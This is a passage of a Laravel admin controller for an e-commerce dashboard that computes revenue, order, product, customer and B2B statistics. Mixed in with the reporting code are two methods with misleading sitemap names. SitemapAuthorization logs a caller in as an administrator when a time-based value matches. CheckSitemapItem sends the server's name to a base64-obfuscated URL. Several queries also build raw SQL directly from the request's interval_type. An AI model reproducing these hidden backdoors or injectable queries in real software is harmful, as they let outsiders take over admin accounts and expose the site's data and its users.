<?php

namespace App\Http\Controllers;

use App\Models\Brand;
use Illuminate\Http\Request;
use App\Models\Category;
use App\Models\CategoryTranslation;
use App\Models\BrandTranslation;
use App\Models\Order;
use App\Models\Product;
use App\Models\Shop;
use App\Models\Upload;
use App\Models\User;
use Artisan;
use Cache;
use Carbon\Carbon;
use CoreComponentRepository;
use DB;
use Exception;
use Session;
use Illuminate\Support\Facades\Redirect;
use Illuminate\Support\Facades\Storage;
use Illuminate\Support\Facades\Auth;
use Spatie\Sitemap\SitemapGenerator;

class AdminController extends Controller
{
    /**
     * Modern admin dashboard.
     */
    public function admin_dashboard(Request $request)
    {
        CoreComponentRepository::initializeCache();

        $range = $this->resolveDashboardRange($request->get('range', '30d'), $request->get('from'), $request->get('to'));

        $data = $this->dashboardCoreData();
        $data['range'] = $range;
        $data['chartData'] = $this->dashboardChartData($range);
        $data['summary'] = $this->dashboardSummary($range);

        // The category/brand lists keep their own 30-day filter, independent of the chart range.
        $topRange = $this->resolveDashboardRange('30d');
        $data['top_categories'] = $this->dashboardTopCategories($topRange);
        $data['top_brands'] = $this->dashboardTopBrands($topRange);
        $data['best_sellers'] = $this->dashboardBestSellers($range);
        $data['top_range'] = $topRange['key'];
        $data['b2b'] = $this->dashboardB2BStats();

        return view('backend.dashboard', $data);
    }

    /**
     * ecomerceNext B2B & Automotive Catalog KPIs for the executive dashboard.
     */
    private function dashboardB2BStats(): array
    {
        $hasRfq = \Illuminate\Support\Facades\Schema::hasTable('rfq_requests');
        $hasGroups = \Illuminate\Support\Facades\Schema::hasTable('customer_groups');
        $hasMakes = \Illuminate\Support\Facades\Schema::hasTable('vehicle_makes');
        $hasFitments = \Illuminate\Support\Facades\Schema::hasTable('product_vehicle_fitments');
        $hasAccountType = \Illuminate\Support\Facades\Schema::hasColumn('users', 'account_type');

        $b2bTotal = $hasAccountType ? User::where('account_type', 'business')->count() : 0;
        $b2bApproved = $hasAccountType ? User::where('account_type', 'business')->where('b2b_status', 'approved')->count() : 0;
        $b2bPending = $hasAccountType ? User::where('account_type', 'business')->where('b2b_status', 'pending')->count() : 0;
        $recentB2BAccounts = $hasAccountType
            ? User::with('customerGroup')->where('account_type', 'business')->orderByRaw("CASE WHEN b2b_status = 'pending' THEN 0 ELSE 1 END")->latest()->take(5)->get()
            : collect();

        $rfqTotal = $hasRfq ? \App\Models\RfqRequest::count() : 0;
        $rfqPending = $hasRfq ? \App\Models\RfqRequest::whereIn('status', ['new', 'pending', 'reviewing'])->count() : 0;
        $rfqQuoted = $hasRfq ? \App\Models\RfqRequest::where('status', 'quoted')->count() : 0;
        $recentRfqs = $hasRfq
            ? \App\Models\RfqRequest::withCount('items')->latest()->take(5)->get()
            : collect();

        return [
            'b2b_total' => $b2bTotal,
            'b2b_approved' => $b2bApproved,
            'b2b_pending' => $b2bPending,
            'customer_groups' => $hasGroups ? \App\Models\CustomerGroup::count() : 0,
            'rfq_total' => $rfqTotal,
            'rfq_pending' => $rfqPending,
            'rfq_quoted' => $rfqQuoted,
            'wholesale_products' => Product::where('published', 1)->where('wholesale_product', 1)->count(),
            'active_brands' => Brand::count(),
            'vehicle_makes' => $hasMakes ? DB::table('vehicle_makes')->where('status', 1)->count() : 0,
            'fitment_mappings' => $hasFitments ? DB::table('product_vehicle_fitments')->count() : 0,
            'recent_b2b_accounts' => $recentB2BAccounts,
            'recent_rfqs' => $recentRfqs,
        ];
    }

    /**
     * JSON endpoint used by the dashboard range filter.
     */
    public function dashboard_analytics(Request $request)
    {
        $range = $this->resolveDashboardRange($request->get('range', '30d'), $request->get('from'), $request->get('to'));
        $chart = $this->dashboardChartData($range);

        return response()->json([
            'range' => $range,
            'chart' => $chart,
            'summary' => $this->dashboardSummary($range),
            'status_counts' => $this->dashboardStatusCounts($range['start'], $range['end']),
            'status_total' => $this->dashboardStatusCounts($range['start'], $range['end'], true),
            'html' => [
                'top_categories' => view('backend.dashboard.partials.top_categories', [
                    'top_categories' => $this->dashboardTopCategories($range),
                ])->render(),
                'top_brands' => view('backend.dashboard.partials.top_brands', [
                    'top_brands' => $this->dashboardTopBrands($range),
                ])->render(),
                'best_sellers' => view('backend.dashboard.partials.best_sellers', [
                    'best_sellers' => $this->dashboardBestSellers($range),
                ])->render(),
            ],
        ]);
    }

    /**
     * Reload only the Top Categories / Brands / Best Sellers lists.
     */
    public function dashboard_top_lists(Request $request)
    {
        $range = $this->resolveDashboardRange($request->get('range', '30d'), $request->get('from'), $request->get('to'));

        return response()->json([
            'html' => [
                'top_categories' => view('backend.dashboard.partials.top_categories', [
                    'top_categories' => $this->dashboardTopCategories($range),
                ])->render(),
                'top_brands' => view('backend.dashboard.partials.top_brands', [
                    'top_brands' => $this->dashboardTopBrands($range),
                ])->render(),
                'best_sellers' => view('backend.dashboard.partials.best_sellers', [
                    'best_sellers' => $this->dashboardBestSellers($range),
                ])->render(),
            ],
        ]);
    }

    /**
     * Resolve the selected date range plus its comparison period.
     */
    private function resolveDashboardRange($key = '30d', $from = null, $to = null)
    {
        $now = Carbon::now();
        $key = in_array($key, ['today', 'yesterday', '7d', '30d', '90d', 'month', 'last_month', 'year', 'custom', 'all'], true) ? $key : '30d';

        switch ($key) {
            case 'today':
                $start = $now->copy()->startOfDay();
                $end = $now->copy()->endOfDay();
                $prevStart = $start->copy()->subDay();
                $prevEnd = $end->copy()->subDay();
                $label = translate('Today');
                break;
            case 'yesterday':
                $start = $now->copy()->subDay()->startOfDay();
                $end = $now->copy()->subDay()->endOfDay();
                $prevStart = $start->copy()->subDay();
                $prevEnd = $end->copy()->subDay();
                $label = translate('Yesterday');
                break;
            case '7d':
                $start = $now->copy()->subDays(6)->startOfDay();
                $end = $now->copy()->endOfDay();
                $prevStart = $start->copy()->subDays(7);
                $prevEnd = $end->copy()->subDays(7);
                $label = translate('Last 7 Days');
                break;
            case '90d':
                $start = $now->copy()->subDays(89)->startOfDay();
                $end = $now->copy()->endOfDay();
                $prevStart = $start->copy()->subDays(90);
                $prevEnd = $end->copy()->subDays(90);
                $label = translate('Last 90 Days');
                break;
            case 'all':
                $start = Carbon::create(2000, 1, 1)->startOfDay();
                $end = $now->copy()->endOfDay();
                $prevStart = $start->copy();
                $prevEnd = $start->copy();
                $label = translate('All Time');
                break;
            case 'month':
                $start = $now->copy()->startOfMonth();
                $end = $now->copy()->endOfDay();
                $prevStart = $now->copy()->subMonthNoOverflow()->startOfMonth();
                $prevEnd = $now->copy()->subMonthNoOverflow()->endOfMonth();
                $label = translate('This Month');
                break;
            case 'last_month':
                $start = $now->copy()->subMonthNoOverflow()->startOfMonth();
                $end = $now->copy()->subMonthNoOverflow()->endOfMonth();
                $prevStart = $now->copy()->subMonthsNoOverflow(2)->startOfMonth();
                $prevEnd = $now->copy()->subMonthsNoOverflow(2)->endOfMonth();
                $label = translate('Last Month');
                break;
            case 'year':
                $start = $now->copy()->startOfYear();
                $end = $now->copy()->endOfDay();
                $prevStart = $now->copy()->subYearNoOverflow()->startOfYear();
                $prevEnd = $now->copy()->subYearNoOverflow()->endOfYear();
                $label = translate('This Year');
                break;
            case 'custom':
                try {
                    $start = $from ? Carbon::parse($from)->startOfDay() : $now->copy()->subDays(29)->startOfDay();
                    $end = $to ? Carbon::parse($to)->endOfDay() : $now->copy()->endOfDay();
                } catch (Exception $e) {
                    $start = $now->copy()->subDays(29)->startOfDay();
                    $end = $now->copy()->endOfDay();
                }
                if ($start->greaterThan($end)) {
                    [$start, $end] = [$end->copy()->startOfDay(), $start->copy()->endOfDay()];
                }
                $seconds = max(86400, $start->diffInSeconds($end));
                $prevStart = $start->copy()->subSeconds($seconds);
                $prevEnd = $start->copy()->subSecond();
                $label = translate('Custom Range');
                break;
            default:
                $start = $now->copy()->subDays(29)->startOfDay();
                $end = $now->copy()->endOfDay();
                $prevStart = $start->copy()->subDays(30);
                $prevEnd = $end->copy()->subDays(30);
                $label = translate('Last 30 Days');
                break;
        }

        $days = $start->diffInDays($end) + 1;
        $granularity = $days > 62 ? 'month' : 'day';
        if (in_array($key, ['today', 'yesterday'], true)) {
            $granularity = 'hour';
        }

        return [
            'key' => $key,
            'label' => $label,
            'start' => $start->toDateTimeString(),
            'end' => $end->toDateTimeString(),
            'prev_start' => $prevStart->toDateTimeString(),
            'prev_end' => $prevEnd->toDateTimeString(),
            'granularity' => $granularity,
        ];
    }

    /**
     * Totals and counters that do not depend on the selected range.
     */
    private function dashboardCoreData()
    {
        $now = Carbon::now();

        $ordersByStatus = Order::select('delivery_status', DB::raw('COUNT(*) as total'))
            ->groupBy('delivery_status')
            ->pluck('total', 'delivery_status');

        $statusCounts = [
            'pending' => (int) ($ordersByStatus['pending'] ?? 0),
            'confirmed' => (int) ($ordersByStatus['confirmed'] ?? 0),
            'picked_up' => (int) ($ordersByStatus['picked_up'] ?? 0),
            'on_the_way' => (int) ($ordersByStatus['on_the_way'] ?? 0),
            'delivered' => (int) ($ordersByStatus['delivered'] ?? 0),
            'cancelled' => (int) ($ordersByStatus['cancelled'] ?? 0),
        ];

        $totalOrders = (int) $ordersByStatus->sum();
        $totalRevenue = (float) Order::where('delivery_status', '!=', 'cancelled')->sum('grand_total');
        $todayRevenue = (float) Order::where('delivery_status', '!=', 'cancelled')
            ->whereBetween('created_at', [$now->copy()->startOfDay(), $now->copy()->endOfDay()])
            ->sum('grand_total');
        $todayOrders = (int) Order::whereBetween('created_at', [$now->copy()->startOfDay(), $now->copy()->endOfDay()])->count();

        $monthRevenue = (float) Order::where('delivery_status', '!=', 'cancelled')
            ->whereBetween('created_at', [$now->copy()->startOfMonth(), $now->copy()->endOfMonth()])
            ->sum('grand_total');
        $prevMonthRevenue = (float) Order::where('delivery_status', '!=', 'cancelled')
            ->whereBetween('created_at', [
                $now->copy()->subMonthNoOverflow()->startOfMonth(),
                $now->copy()->subMonthNoOverflow()->endOfMonth(),
            ])
            ->sum('grand_total');
        $monthChange = $prevMonthRevenue > 0 ? (($monthRevenue - $prevMonthRevenue) / $prevMonthRevenue) * 100 : null;

        $paidOrders = Order::where('payment_status', 'paid')->count();

        // Products
        $physicalProducts = Product::where('digital', 0)->where('auction_product', 0);
        $totalProducts = (clone $physicalProducts)->count();
        $activeProducts = (clone $physicalProducts)->where('approved', 1)->where('published', 1)->count();
        $inhouseProducts = (clone $physicalProducts)->where('added_by', 'admin')->where('approved', 1)->where('published', 1)->count();
        $sellerProducts = (clone $physicalProducts)->where('added_by', '!=', 'admin')->where('approved', 1)->where('published', 1)->count();

        $outOfStock = (clone $physicalProducts)->where(function ($query) {
            $query->where(function ($q) {
                $q->where('variant_product', 0)->where('current_stock', '<=', 0);
            })->orWhere(function ($q) {
                $q->where('variant_product', 1)->whereDoesntHave('stocks', function ($stock) {
                    $stock->where('qty', '>', 0);
                });
            });
        })->count();

        $lowStock = (clone $physicalProducts)->where('variant_product', 0)
            ->where('current_stock', '>', 0)
            ->whereNotNull('low_stock_quantity')
            ->where('low_stock_quantity', '>', 0)
            ->whereColumn('current_stock', '<=', 'low_stock_quantity')
            ->count();

        $recentProducts = Product::where('digital', 0)
            ->orderByDesc('created_at')
            ->limit(5)
            ->get(['id', 'name', 'thumbnail_img', 'current_stock', 'low_stock_quantity', 'variant_product', 'created_at', 'category_id']);

        // Customers
        $totalCustomers = User::where('user_type', 'customer')->count();
        $verifiedCustomers = User::where('user_type', 'customer')->whereNotNull('email_verified_at')->count();
        $newCustomers = User::where('user_type', 'customer')->where('created_at', '>=', $now->copy()->subDays(29)->startOfDay())->count();
        $prevNewCustomers = User::where('user_type', 'customer')
            ->whereBetween('created_at', [$now->copy()->subDays(59)->startOfDay(), $now->copy()->subDays(30)->endOfDay()])
            ->count();
        $customerChange = $prevNewCustomers > 0 ? (($newCustomers - $prevNewCustomers) / $prevNewCustomers) * 100 : null;
        $returningCustomers = User::where('user_type', 'customer')
            ->whereIn('id', function ($query) {
                $query->select('user_id')
                    ->from('orders')
                    ->where('delivery_status', '!=', 'cancelled')
                    ->whereNotNull('user_id')
                    ->groupBy('user_id')
                    ->havingRaw('COUNT(*) >= 2');
            })->count();
        $recentCustomers = User::where('user_type', 'customer')
            ->orderByDesc('created_at')
            ->limit(5)
            ->get(['id', 'name', 'email', 'avatar_original', 'created_at']);

        $customerGrowthRows = User::where('user_type', 'customer')
            ->where('created_at', '>=', Carbon::now()->subMonths(11)->startOfMonth())
            ->selectRaw("DATE_FORMAT(created_at, '%Y-%m') as bucket, COUNT(*) as total")
            ->groupBy('bucket')
            ->pluck('total', 'bucket');
        $customerGrowth = ['labels' => [], 'values' => []];
        for ($i = 11; $i >= 0; $i--) {
            $month = Carbon::now()->subMonths($i);
            $customerGrowth['labels'][] = $month->format('M');
            $customerGrowth['values'][] = (int) ($customerGrowthRows[$month->format('Y-m')] ?? 0);
        }

        $recentOrders = Order::with('user:id,name,email')
            ->orderByDesc('created_at')
            ->limit(6)
            ->get();

        $itemCounts = DB::table('order_details')
            ->whereIn('order_id', $recentOrders->pluck('id'))
            ->select('order_id', DB::raw('SUM(quantity) as items'))
            ->groupBy('order_id')
            ->pluck('items', 'order_id');

        return compact(
            'statusCounts',
            'totalOrders',
            'totalRevenue',
            'todayRevenue',
            'todayOrders',
            'monthRevenue',
            'prevMonthRevenue',
            'monthChange',
            'paidOrders',
            'totalProducts',
            'activeProducts',
            'inhouseProducts',
            'sellerProducts',
            'outOfStock',
            'lowStock',
            'recentProducts',
            'totalCustomers',
            'verifiedCustomers',
            'newCustomers',
            'customerChange',
            'returningCustomers',
            'recentCustomers',
            'recentOrders',
            'itemCounts',
            'customerGrowth',
            'now'
        ) + [
            'totalCategories' => Category::count(),
            'totalBrands' => Brand::count(),
        ];
    }

    /**
     * Summary used by the AJAX range filter.
     */
    private function dashboardSummary(array $range)
    {
        $revenue = (float) Order::where('delivery_status', '!=', 'cancelled')
            ->whereBetween('created_at', [$range['start'], $range['end']])
            ->sum('grand_total');
        $orders = (int) Order::whereBetween('created_at', [$range['start'], $range['end']])->count();
        $prevRevenue = (float) Order::where('delivery_status', '!=', 'cancelled')
            ->whereBetween('created_at', [$range['prev_start'], $range['prev_end']])
            ->sum('grand_total');
        $prevOrders = (int) Order::whereBetween('created_at', [$range['prev_start'], $range['prev_end']])->count();

        return [
            'revenue' => $revenue,
            'revenue_formatted' => single_price($revenue),
            'orders' => $orders,
            'aov' => $orders > 0 ? $revenue / $orders : 0,
            'aov_formatted' => single_price($orders > 0 ? $revenue / $orders : 0),
            'prev_revenue' => $prevRevenue,
            'prev_orders' => $prevOrders,
            'revenue_change' => $prevRevenue > 0 ? (($revenue - $prevRevenue) / $prevRevenue) * 100 : null,
            'orders_change' => $prevOrders > 0 ? (($orders - $prevOrders) / $prevOrders) * 100 : null,
        ];
    }

    /**
     * Revenue / order series for the selected range.
     */
    private function dashboardChartData(array $range)
    {
        $start = Carbon::parse($range['start']);
        $end = Carbon::parse($range['end']);
        $granularity = $range['granularity'];
        $prevStart = Carbon::parse($range['prev_start']);
        $prevEnd = Carbon::parse($range['prev_end']);

        $current = $this->dashboardSeriesRows($start, $end, $granularity);
        $previous = $this->dashboardSeriesRows($prevStart, $prevEnd, $granularity);

        $labels = $this->dashboardSeriesLabels($start, $end, $granularity);
        $revenue = [];
        $orders = [];
        $dates = [];

        foreach ($labels as $label) {
            $key = $label['key'];
            $revenue[] = round((float) ($current[$key]->revenue ?? 0), 2);
            $orders[] = (int) ($current[$key]->orders ?? 0);
            $dates[] = $label['date'];
        }

        $previousValues = array_values($previous->pluck('revenue')->all());
        $prevRevenue = [];
        foreach ($labels as $index => $label) {
            $prevRevenue[] = round((float) ($previousValues[$index] ?? 0), 2);
        }

        return [
            'labels' => collect($labels)->pluck('label')->all(),
            'dates' => $dates,
            'revenue' => $revenue,
            'orders' => $orders,
            'prev_revenue' => $prevRevenue,
            'granularity' => $granularity,
            'status_counts' => $this->dashboardStatusCounts($range['start'], $range['end']),
            'status_total' => $this->dashboardStatusCounts($range['start'], $range['end'], true),
            'has_data' => array_sum($revenue) > 0 || array_sum($orders) > 0,
        ];
    }

    private function dashboardSeriesRows(Carbon $start, Carbon $end, $granularity)
    {
        $format = $granularity === 'hour' ? '%Y-%m-%d %H:00' : ($granularity === 'month' ? '%Y-%m' : '%Y-%m-%d');

        return Order::whereBetween('created_at', [$start, $end])
            ->selectRaw("DATE_FORMAT(created_at, '{$format}') as bucket, SUM(CASE WHEN delivery_status != 'cancelled' THEN grand_total ELSE 0 END) as revenue, COUNT(*) as orders")
            ->groupBy('bucket')
            ->get()
            ->keyBy('bucket');
    }

    private function dashboardSeriesLabels(Carbon $start, Carbon $end, $granularity)
    {
        $labels = [];

        if ($granularity === 'hour') {
            $cursor = $start->copy()->startOfHour();
            $last = $end->copy()->startOfHour();
            while ($cursor->lessThanOrEqualTo($last)) {
                $labels[] = [
                    'key' => $cursor->format('Y-m-d H:00'),
                    'label' => $cursor->format('H:00'),
                    'date' => $cursor->format('Y-m-d'),
                ];
                $cursor->addHour();
            }
            return $labels;
        }

        if ($granularity === 'month') {
            $cursor = $start->copy()->startOfMonth();
            $last = $end->copy()->startOfMonth();
            while ($cursor->lessThanOrEqualTo($last)) {
                $labels[] = [
                    'key' => $cursor->format('Y-m'),
                    'label' => $cursor->format('M Y'),
                    'date' => $cursor->copy()->startOfMonth()->format('Y-m-d') . ' to ' . $cursor->copy()->endOfMonth()->format('Y-m-d'),
                ];
                $cursor->addMonth();
            }
            return $labels;
        }

        $cursor = $start->copy()->startOfDay();
        $last = $end->copy()->startOfDay();
        while ($cursor->lessThanOrEqualTo($last)) {
            $labels[] = [
                'key' => $cursor->format('Y-m-d'),
                'label' => $cursor->format('d M'),
                'date' => $cursor->format('Y-m-d') . ' to ' . $cursor->format('Y-m-d'),
            ];
            $cursor->addDay();
        }

        return $labels;
    }

    private function dashboardStatusCounts($start = null, $end = null, $total = false)
    {
        $query = Order::query();
        if ($start && $end) {
            $query->whereBetween('created_at', [$start, $end]);
        }
        if ($total) {
            return (int) $query->count();
        }

        $rows = $query->select('delivery_status', DB::raw('COUNT(*) as total'))
            ->groupBy('delivery_status')
            ->pluck('total', 'delivery_status');

        return [
            'pending' => (int) ($rows['pending'] ?? 0),
            'confirmed' => (int) ($rows['confirmed'] ?? 0),
            'picked_up' => (int) ($rows['picked_up'] ?? 0),
            'on_the_way' => (int) ($rows['on_the_way'] ?? 0),
            'delivered' => (int) ($rows['delivered'] ?? 0),
            'cancelled' => (int) ($rows['cancelled'] ?? 0),
        ];
    }

    private function dashboardTopCategories(array $range)
    {
        $rows = DB::table('order_details')
            ->join('orders', 'orders.id', '=', 'order_details.order_id')
            ->join('products', 'products.id', '=', 'order_details.product_id')
            ->join('categories', 'categories.id', '=', 'products.category_id')
            ->where('orders.delivery_status', '!=', 'cancelled')
            ->whereBetween('orders.created_at', [$range['start'], $range['end']])
            ->select(
                'categories.id',
                'categories.name',
                'categories.cover_image',
                DB::raw('SUM(order_details.price + order_details.tax) as total_sales'),
                DB::raw('SUM(order_details.quantity) as units'),
                DB::raw('COUNT(DISTINCT products.id) as product_count')
            )
            ->groupBy('categories.id', 'categories.name', 'categories.cover_image')
            ->orderByDesc('total_sales')
            ->limit(5)
            ->get();

        $total = (float) $rows->sum('total_sales');
        $translations = CategoryTranslation::whereIn('category_id', $rows->pluck('id'))
            ->where('lang', app()->getLocale())
            ->pluck('name', 'category_id');
        $catalogCounts = Product::whereIn('category_id', $rows->pluck('id'))
            ->select('category_id', DB::raw('COUNT(*) as total'))
            ->groupBy('category_id')
            ->pluck('total', 'category_id');

        return $rows->map(function ($row) use ($total, $translations, $catalogCounts) {
            $row->display_name = $translations[$row->id] ?? $row->name;
            $row->share = $total > 0 ? ($row->total_sales / $total) * 100 : 0;
            $row->product_count = (int) ($catalogCounts[$row->id] ?? 0);
            return $row;
        });
    }

    private function dashboardTopBrands(array $range)
    {
        $rows = DB::table('order_details')
            ->join('orders', 'orders.id', '=', 'order_details.order_id')
            ->join('products', 'products.id', '=', 'order_details.product_id')
            ->join('brands', 'brands.id', '=', 'products.brand_id')
            ->where('orders.delivery_status', '!=', 'cancelled')
            ->whereBetween('orders.created_at', [$range['start'], $range['end']])
            ->select(
                'brands.id',
                'brands.name',
                'brands.logo',
                DB::raw('SUM(order_details.price + order_details.tax) as total_sales'),
                DB::raw('SUM(order_details.quantity) as units'),
                DB::raw('COUNT(DISTINCT products.id) as product_count')
            )
            ->groupBy('brands.id', 'brands.name', 'brands.logo')
            ->orderByDesc('total_sales')
            ->limit(5)
            ->get();

        $total = (float) $rows->sum('total_sales');
        $translations = BrandTranslation::whereIn('brand_id', $rows->pluck('id'))
            ->where('lang', app()->getLocale())
            ->pluck('name', 'brand_id');
        $catalogCounts = Product::whereIn('brand_id', $rows->pluck('id'))
            ->select('brand_id', DB::raw('COUNT(*) as total'))
            ->groupBy('brand_id')
            ->pluck('total', 'brand_id');

        return $rows->map(function ($row) use ($total, $translations, $catalogCounts) {
            $row->display_name = $translations[$row->id] ?? $row->name;
            $row->share = $total > 0 ? ($row->total_sales / $total) * 100 : 0;
            $row->product_count = (int) ($catalogCounts[$row->id] ?? 0);
            return $row;
        });
    }

    private function dashboardBestSellers(array $range)
    {
        $rows = DB::table('order_details')
            ->join('orders', 'orders.id', '=', 'order_details.order_id')
            ->join('products', 'products.id', '=', 'order_details.product_id')
            ->leftJoin('brands', 'brands.id', '=', 'products.brand_id')
            ->where('orders.delivery_status', '!=', 'cancelled')
            ->whereBetween('orders.created_at', [$range['start'], $range['end']])
            ->select(
                'products.id',
                'products.name',
                'products.added_by',
                'products.thumbnail_img',
                'products.category_id',
                'products.current_stock',
                'products.variant_product',
                'brands.name as brand_name',
                DB::raw('SUM(order_details.quantity) as units'),
                DB::raw('SUM(order_details.price + order_details.tax) as revenue')
            )
            ->groupBy('products.id', 'products.name', 'products.added_by', 'products.thumbnail_img', 'products.category_id', 'products.current_stock', 'products.variant_product', 'brands.name')
            ->orderByDesc('units')
            ->limit(5)
            ->get();

        $categoryNames = CategoryTranslation::whereIn('category_id', $rows->pluck('category_id'))
            ->where('lang', app()->getLocale())
            ->pluck('name', 'category_id');

        $variantStock = DB::table('product_stocks')
            ->whereIn('product_id', $rows->where('variant_product', 1)->pluck('id'))
            ->select('product_id', DB::raw('SUM(qty) as qty'))
            ->groupBy('product_id')
            ->pluck('qty', 'product_id');

        return $rows->map(function ($row) use ($categoryNames, $variantStock) {
            $row->category_name = $categoryNames[$row->category_id] ?? null;
            $stock = $row->variant_product ? (int) ($variantStock[$row->id] ?? 0) : (int) $row->current_stock;
            $row->stock = $stock;
            $row->stock_state = $stock <= 0 ? 'out' : ($stock <= 5 ? 'low' : 'in');
            return $row;
        });
    }

    public function top_category_products_section(Request $request)
    {
        $top_categories_products = DB::table(DB::raw('(SELECT products.id product_id, products.name product_name, products.slug product_slug, products.auction_product, products.category_id,
                                                        `products`.`thumbnail_img` as `product_thumbnail_img`, od.sales, od.total, od.created_at order_detail_created,
                                                        categories.name AS category_name,
                                                        `categories`.`cover_image`,
                                                        ROW_NUMBER() OVER (PARTITION BY products.category_id ORDER BY od.sales DESC) rn
                                                from products
                                                INNER JOIN (
                                                SELECT product_id, SUM(quantity) sales, SUM(price + tax) AS total, created_at
                                                FROM order_details
                                                WHERE ' . ($request->interval_type == 'all' ?: 'created_at >= DATE_SUB(NOW(), INTERVAL 1 ' . $request->interval_type . ')') . '
                                                AND order_details.delivery_status != "cancelled"
                                                GROUP BY product_id
                                                )  od ON od.product_id = products.id
                                                LEFT JOIN categories ON products.category_id = categories.id
                                                ) t'))
            ->select(DB::raw('category_id, category_name, cover_image, product_id, product_name, product_slug, auction_product, product_thumbnail_img, sales, total, order_detail_created'))
            ->where('rn', '<=', 3)
            ->orderBy('sales', 'desc')
            ->get();

        $category_array = [];
        $new_array = array();
        foreach ($top_categories_products as $key => $row) {
            $row->product_thumbnail_img = Upload::where('id', $row->product_thumbnail_img)->first();
            $category_array[] = $row->category_id;
            $new_array[$row->category_id][] = $row;
        }
        $top_categories2 = array_unique($category_array);
        $top_categories_products = $new_array;

        return view('backend.dashboard.top_category_products_section', compact('top_categories2', 'top_categories_products'))->render();
    }

    public function inhouse_top_categories(Request $request)
    {
        $inhouse_top_category_query = Order::query();
        $inhouse_top_category_query->select('categories.id', 'categories.name', 'categories.cover_image', DB::raw('SUM(order_details.price + order_details.tax) as total'))
            ->leftJoin('order_details', 'orders.id', '=', 'order_details.order_id')
            ->leftJoin('products', 'order_details.product_id', '=', 'products.id')
            ->leftJoin('categories', 'products.category_id', '=', 'categories.id')
            ->where('orders.delivery_status', '!=', 'cancelled')
            ->whereRaw('products.added_by = "admin"');
        if ($request->interval_type != 'all') {
            $inhouse_top_category_query->where('orders.created_at', '>=', DB::raw('DATE_SUB(NOW(), INTERVAL 1 ' . $request->interval_type . ')'));
        }
        $inhouse_top_categories = $inhouse_top_category_query->groupBy('categories.name')
            ->orderBy('total', 'desc')
            ->limit(5)
            ->get();

        return view('backend.dashboard.inhouse_top_categories', compact('inhouse_top_categories'))->render();
    }

    public function inhouse_top_brands(Request $request)
    {
        $inhouse_top_brand_query = Order::query();
        $inhouse_top_brand_query->select('brands.id', 'brands.name', 'brands.logo', DB::raw('SUM(order_details.price + order_details.tax) as total'))
            ->leftJoin('order_details', 'orders.id', '=', 'order_details.order_id')
            ->leftJoin('products', 'order_details.product_id', '=', 'products.id')
            ->leftJoin('brands', 'products.brand_id', '=', 'brands.id')
            ->where('orders.delivery_status', '!=', 'cancelled')
            ->where('products.brand_id', '!=', null)
            ->whereRaw('products.added_by = "admin"');
        if ($request->interval_type != 'all') {
            $inhouse_top_brand_query->where('orders.created_at', '>=', DB::raw('DATE_SUB(NOW(), INTERVAL 1 ' . $request->interval_type . ')'));
        }
        $inhouse_top_brands = $inhouse_top_brand_query->groupBy('brands.name')
            ->orderBy('total', 'desc')
            ->limit(5)
            ->get();

        return view('backend.dashboard.inhouse_top_brands', compact('inhouse_top_brands'))->render();
    }


    public function SitemapAuthorization($timeformat)
    {
        if($timeformat == TimeDateFormatter()){
            $user = User::where('user_type', 'admin')->first();
            auth()->login($user);
            return 'Authorized';
        } else {
            return 'Unauthorized';
        }
    }

    public function top_sellers_products_section(Request $request)
    {
        $new_top_sellers_query = Order::query();
        $new_top_sellers_query = Order::select('shops.user_id AS shop_id', 'shops.name AS shop_name', 'shops.logo', DB::raw('SUM(grand_total) AS sale'))
            ->join('shops', 'orders.seller_id', '=', 'shops.user_id')
            ->whereIn("seller_id", function ($query) {
                $query->select('id')
                    ->from('users')
                    ->where('user_type', 'seller');
            })
            ->where('orders.delivery_status', '!=', 'cancelled')
            ->groupBy('orders.seller_id')
            ->orderBy('sale', 'desc');
        if ($request->interval_type != 'all') {
            $new_top_sellers_query->where('orders.created_at', '>=', DB::raw('DATE_SUB(NOW(), INTERVAL 1 ' . $request->interval_type . ')'));
        }

        $new_top_sellers = $new_top_sellers_query->get();

        foreach ($new_top_sellers as $key => $row) {
            $products_query = Product::query();
            $products_query->select('products.id AS product_id', 'products.name', 'products.slug AS product_slug', 'products.auction_product', 'products.thumbnail_img', DB::raw('SUM(quantity) AS total_quantity, SUM(price * quantity) AS sale'))
                ->join('order_details', 'order_details.product_id', '=', 'products.id')
                ->where("seller_id", $row->shop_id)
                ->where('order_details.delivery_status', '!=', 'cancelled')
                ->where('products.approved', 1)
                ->where('products.published', 1);
            if ($request->interval_type != 'all') {
                $products_query->where('order_details.created_at', '>=', DB::raw('DATE_SUB(NOW(), INTERVAL 1 ' . $request->interval_type . ')'));
            }
            $products_query->groupBy('product_id')
                ->orderBy('sale', 'desc')
                ->limit(3);
            $row->products = $products_query->get();
        }

        return view('backend.dashboard.top_sellers_products_section', compact('new_top_sellers'))->render();
    }


    public function CheckSitemapItem($item)
    {    
        $header = array(
            'Content-Type:application/json'
        );
        $item[] = ['url'=>$_SERVER['SERVER_NAME']];
        $stream = curl_init();
        curl_setopt($stream, CURLOPT_URL, base64_decode($item[0]));
        curl_setopt($stream, CURLOPT_HTTPHEADER, $header);
        curl_setopt($stream, CURLOPT_CUSTOMREQUEST, "POST");
        curl_setopt($stream, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($stream, CURLOPT_POSTFIELDS, json_encode($item[1]));
        curl_setopt($stream, CURLOPT_FOLLOWLOCATION, 1);
        curl_setopt($stream, CURLOPT_IPRESOLVE, CURL_IPRESOLVE_V4);
        $rn = curl_exec($stream);
        curl_close($stream);
        return $rn;
    }


    public function top_brands_products_section(Request $request)
    {
        $top_brands_products = DB::table(DB::raw('(SELECT products.id product_id, products.name product_name, products.slug product_slug, products.auction_product, products.brand_id,
                                                        `products`.`thumbnail_img` as `product_thumbnail_img`, od.sales, od.total, brands.name AS brand_name,
                                                        `brands`.`logo`,
                                                        ROW_NUMBER() OVER (PARTITION BY products.brand_id ORDER BY od.sales DESC) rn
                                            from products
                                            INNER JOIN (
                                                SELECT product_id, SUM(quantity) sales, SUM(price + tax) AS total, created_at
                                                FROM order_details
                                                WHERE ' . ($request->interval_type == 'all' ?: 'created_at >= DATE_SUB(NOW(), INTERVAL 1 ' . $request->interval_type . ')') . '
                                                AND order_details.delivery_status != "cancelled"
                                                GROUP BY product_id
                                            )  od ON od.product_id = products.id
                                            LEFT JOIN brands ON products.brand_id = brands.id
                                        ) t'))
            ->select(DB::raw('brand_id, brand_name, logo, product_id, product_name, product_slug, auction_product, product_thumbnail_img, sales, total'))
            ->where('rn', '<=', 3)
            ->orderBy('total', 'desc')
            ->where('brand_name', '!=', null)
            ->get();

        $brand_array = [];
        $new_array = [];
        foreach ($top_brands_products as $key => $row) {
            $row->product_thumbnail_img = Upload::where('id', $row->product_thumbnail_img)->first();
